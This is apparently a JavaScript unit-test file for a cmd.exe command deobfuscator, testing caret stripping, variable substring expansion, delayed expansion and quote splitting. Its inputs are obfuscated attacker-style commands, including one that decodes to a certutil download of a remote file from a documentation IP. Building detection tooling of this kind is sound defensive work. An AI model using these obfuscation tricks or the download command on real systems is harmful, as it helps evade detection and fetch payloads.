import assert from "node:assert/strict";
import { test } from "node:test";

import { deobfuscateCmd, dropSetStatements, stripCarets, substring } from "../assets/js/lib/cmdobf.js";

const titles = (r) => r.findings.map((f) => f.title);

test("cmdobf: caret stripping honours quotes, nested cmd /c and line continuation", () => {
  assert.equal(stripCarets("p^o^w^e^r"), "power");
  assert.equal(stripCarets('echo "a^b"'), 'echo "a^b"', "inside quotes carets are literal");
  assert.equal(stripCarets("a^^b"), "a^b", "escaped caret");
  assert.equal(deobfuscateCmd('c^m^d /c "w^h^o^a^m^i /all"').output, 'cmd /c "whoami /all"', "nested cmd re-parses the quoted string");
  assert.equal(deobfuscateCmd("ech^\no hi").output, "echo hi");
  const r = deobfuscateCmd("w^h^o^a^m^i");
  assert.ok(titles(r).includes("Caret obfuscation (5 ^)"));
  assert.equal(r.findings[0].attack, "T1027.010");
});

test("cmdobf: substring semantics match cmd.exe", () => {
  assert.equal(substring("abcdef", 1, 2), "bc");
  assert.equal(substring("abcdef", -2), "ef");
  assert.equal(substring("abcdef", 2), "cdef");
  assert.equal(substring("abcdef", 1, -1), "bcde");
  assert.equal(substring("abcdef", -3, 1), "d");
  assert.equal(substring("abc", 5, 1), "");
  assert.equal(substring("abc", 1, -5), "");
});

test("cmdobf: built-in ComSpec substrings spell commands", () => {
  const r = deobfuscateCmd("%COMSPEC:~-16,1%%COMSPEC:~-1%%COMSPEC:~-13,1% x=1");
  assert.equal(r.output, "set x=1");
  assert.ok(titles(r).includes("Characters taken from built-in environment variables"));
  assert.ok(r.variables.some((v) => v.name === "comspec" && v.source === "environment default"));
});

test("cmdobf: set + delayed expansion, with caret-escaped pipe kept in the value", () => {
  const r = deobfuscateCmd('cmd /V:ON /C "set b=ami&& set a=who&& set c= /all^|findstr S-1&& call !a!!b!!c!"');
  assert.match(r.output, /call whoami \/all\|findstr S-1"$/);
  assert.equal(r.command, 'cmd /V:ON /C "whoami /all|findstr S-1"');
  assert.ok(titles(r).includes("Delayed expansion (!var! or cmd /V)"));
  assert.ok(titles(r).includes("3 variables used to assemble the command"));
  assert.equal(r.variables.find((v) => v.name === "c").value, " /all|findstr S-1");
});

test("cmdobf: call double expansion in a batch file", () => {
  const r = deobfuscateCmd("set k=lrxteucim\ncall %%k:~6,1%%%%k:~4,1%%%%k:~1,1%%%%k:~3,1%%%%k:~5,1%%%%k:~3,1%%%%k:~7,1%%%%k:~0,1%% -urlcache -f http://198.51.100.23/p.txt");
  assert.equal(r.command, "certutil -urlcache -f http://198.51.100.23/p.txt");
  assert.ok(r.steps.some((s) => s.name === "Applied call double expansion"));
  assert.ok(titles(r).includes("8 variable substring expansions"));
  assert.equal(deobfuscateCmd("for %%i in (a b) do echo %%i").output, "for %%i in (a b) do echo %%i", "without call, %% is left alone");
});

test("cmdobf: find/replace, quote splitting and separators", () => {
  assert.equal(deobfuscateCmd("set s=xhoami&& call %s:x=w% /all").command, "whoami /all");
  assert.equal(deobfuscateCmd("set s=abcCALC&& %s:*c=%").command, "CALC", "*find= removes the prefix");
  const q = deobfuscateCmd('cmd,;/c,c""al"c."exe');
  assert.equal(q.output, "cmd /c calc.exe");
  assert.ok(titles(q).includes("Quote splitting"));
  assert.ok(titles(q).includes("Odd separators after cmd"));
});

test("cmdobf: unresolved variables, clean input, dropSetStatements", () => {
  const u = deobfuscateCmd("%unknownvar%\\x.exe");
  assert.ok(titles(u).includes("Some variables could not be resolved"));
  const clean = deobfuscateCmd("ipconfig /all");
  assert.equal(clean.output, "ipconfig /all");
  assert.equal(clean.changed, false);
  assert.deepEqual(clean.findings, []);
  assert.equal(dropSetStatements('set a=1&& set "b=2"& echo hi'), "echo hi");
  assert.equal(dropSetStatements("set a=1\necho %a%"), "echo %a%");
});
